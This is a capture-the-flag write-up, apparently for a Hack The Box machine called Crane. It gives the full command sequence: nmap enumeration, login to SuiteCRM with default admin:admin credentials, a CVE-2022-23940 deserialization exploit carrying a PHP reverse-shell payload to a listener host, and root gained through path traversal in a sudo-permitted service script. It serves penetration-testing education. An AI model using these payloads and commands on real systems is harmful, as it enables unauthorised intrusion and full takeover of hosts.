# Crane — Hack The Box Write-up

## Target Information

* **Target:** Crane
* **IP:** `192.168.60.215`
* **Web Service:** HTTP (Port 80)
* **Application:** SuiteCRM
* **CVE:** CVE-2022-23940
* **Initial Access:** `www-data`
* **Privilege Escalation:** Sudo misconfiguration

---

## 1. Enumeration — Port Scan

Started with a full service scan to identify exposed services and applications.

```bash
nmap 192.168.60.215 -sV -sC -T5
```

Output:

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-08 15:26 +0500
Nmap scan report for 192.168.60.215
Host is up (0.031s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 37:80:01:4a:43:86:30:c9:79:e7:fb:7f:3b:a4:1e:dd (RSA)
|   256 b6:18:a1:e1:98:fb:6c:c6:87:55:45:10:c6:d4:45:b9 (ECDSA)
|_  256 ab:8f:2d:e8:a2:04:e7:b7:65:d3:fe:5e:93:1e:03:67 (ED25519)
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
| http-robots.txt: 1 disallowed entry 
|_/
|_http-server-header: Apache/2.4.38 (Debian)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-title: SuiteCRM
|_Requested resource was index.php?action=Login&module=Users
3306/tcp open  mysql   MySQL (unauthorized)
MAC Address: BC:24:11:97:B0:10 (Proxmox Server Solutions GmbH)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Key findings:

* **22/tcp** — OpenSSH 7.9p1 (Debian)
* **80/tcp** — Apache 2.4.38 serving a **SuiteCRM** web application
* **3306/tcp** — MySQL (no unauthenticated remote access)

The `index.php?action=Login&module=Users` path on port 80 confirmed the login page of SuiteCRM.

---

## 2. Access — SuiteCRM Login (admin:admin)

The login page was tested with the default/weak credential pair **admin:admin**, which succeeded. This highlights a common real-world misconfiguration — SuiteCRM's default admin password left unchanged after installation.

Once logged in, the **Documents** module showed previously uploaded files. The screenshot below shows the "Document Revisions" panel for a document named `php-reverse-shell.php.txt`, with two revisions created by the `admin` user — meaning arbitrary files can be uploaded and stored through the Documents module, which later becomes part of the code-execution chain exploited via **CVE-2022-23940**.

![Document Revisions panel — php-reverse-shell.php.txt with 2 revisions](./crane-document-revisions.png)

> **Note:** The panel above is the "Document Revisions" section of the SuiteCRM Documents module, showing file versions, creation dates, and the creator (admin).

---

## 3. Initial Access — CVE-2022-23940

**CVE-2022-23940** is a **PHP Object Injection / Insecure Deserialization** vulnerability in SuiteCRM, affecting versions up to 7.12.4.

The vulnerability lives in the **Scheduled Reports** feature and insecure deserialization. The exploitation flow:

1. Access the **Scheduled Reports** functionality via the admin panel.
2. Create a malicious scheduled report.
3. Inject a serialized object through the `email_recipients` parameter.
4. Use a gadget chain in the **Monolog** library to achieve code execution via deserialization.
5. Trigger the scheduled report to execute the payload.

Using the public exploit script (`exploit.py`):

```bash
./exploit.py -h http://192.168.60.215 -u admin -p admin --payload "php -r '\$sock=fsockopen(\"192.168.60.54\", 4444); exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
```

Output:

```text
INFO:CVE-2022-23940:Login did work - Trying to create scheduled report
INFO:CVE-2022-23940:Succesfully created scheduled report with id 2b57640f-f350-ad56-a8cd-6b17d51903c0. Enjoy your command execution :)
INFO:CVE-2022-23940:Triggering the scheduled report...
INFO:CVE-2022-23940:Report triggered, check your listener
```

On the listener side:

```bash
nc -lvnp 4444
```

A reverse shell connected back, granting a shell on the target as **`www-data`**.

**Result:** Shell obtained as `www-data`.

---

## 4. Privilege Escalation — Enumeration

Checked sudo permissions from the `www-data` shell:

```bash
sudo -l
```

Output:

```text
User www-data may run the following commands:
    (ALL) NOPASSWD: /usr/sbin/service
```

This shows `www-data` can run `/usr/sbin/service` as **root**, without a password (`NOPASSWD`).

---

## 5. Analyzing the Sudo Configuration

Inspected the internal logic of the `/usr/sbin/service` script:

```bash
head -100 /usr/sbin/service
```

Key lines identified:

```bash
SERVICEDIR="/etc/init.d"
```

```bash
SERVICE="${1}"
```

```bash
exec env -i ... "$SERVICEDIR/$SERVICE" ${ACTION} ${OPTIONS}
```

The script takes the user-supplied `${1}` (service name) and directly concatenates it with `/etc/init.d/` to build the final executable path, then runs it as **root**.

An initial attempt with a plain absolute path like `/bin/bash` failed, since the script always prepends `/etc/init.d/` — meaning exploitation requires path traversal (e.g. `../../bin/bash`) or pointing to a crafted/fake script placed inside `/etc/init.d/`.

This step demonstrates why **understanding how privileged scripts process user-controlled arguments** is critical for privilege escalation.

---

## 6. Exploiting the Path Traversal — Root Shell

Confirmed that `/etc/init.d` is owned by `root` and not writable by `www-data`:

```bash
ls -ld /etc/init.d
```

Output:

```text
drwxr-xr-x 2 root root 4096 Aug 24  2023 /etc/init.d
```

Since the directory itself can't be modified, path traversal was used to break out of the `/etc/init.d/` prefix that the script concatenates onto the supplied argument, pointing it directly at `/bin/bash` instead:

```bash
sudo /usr/sbin/service ../../bin/bash -p
```

This resolves to `/etc/init.d/../../bin/bash`, which collapses to `/bin/bash`, executed with root privileges (the `-p` flag preserves privileges instead of dropping them).

Output:

```text
whoami
root
ls -la
total 72
drwxr-xr-x  18 root root  4096 Jun 13  2023 .
drwxr-xr-x  18 root root  4096 Jun 13  2023 ..
lrwxrwxrwx   1 root root     7 Jul 14  2022 bin -> usr/bin
drwxr-xr-x   3 root root  4096 Aug 24  2023 boot
drwxr-xr-x  17 root root  3060 Dec  8 04:27 dev
-rw-r--r--   1 root root    94 May 17  2023 docker-compose-linux-x86_64.sha256
drwxr-xr-x  85 root root  4096 Dec  8 ...
```

**Result:** Full **root** shell obtained via sudo path-traversal abuse of `/usr/sbin/service`.

---

## 7. Conclusion

**Crane** demonstrates a complete Linux attack chain — from web application enumeration to local privilege escalation research.

**Key techniques:**

* Nmap service enumeration
* Software version identification
* CVE research (CVE-2022-23940)
* Logging into SuiteCRM admin panel via a weak credential (`admin:admin`)
* PHP insecure deserialization
* Monolog gadget chain
* Reverse shell for initial access
* Linux sudo enumeration (`sudo -l`)
* Source code analysis of privileged scripts (`/usr/sbin/service`)
* Path traversal abuse to escape a script's hardcoded directory prefix and gain a root shell

**Main takeaway:** Software version identification, checking for default/weak credentials, and source code analysis are essential skills in penetration testing.
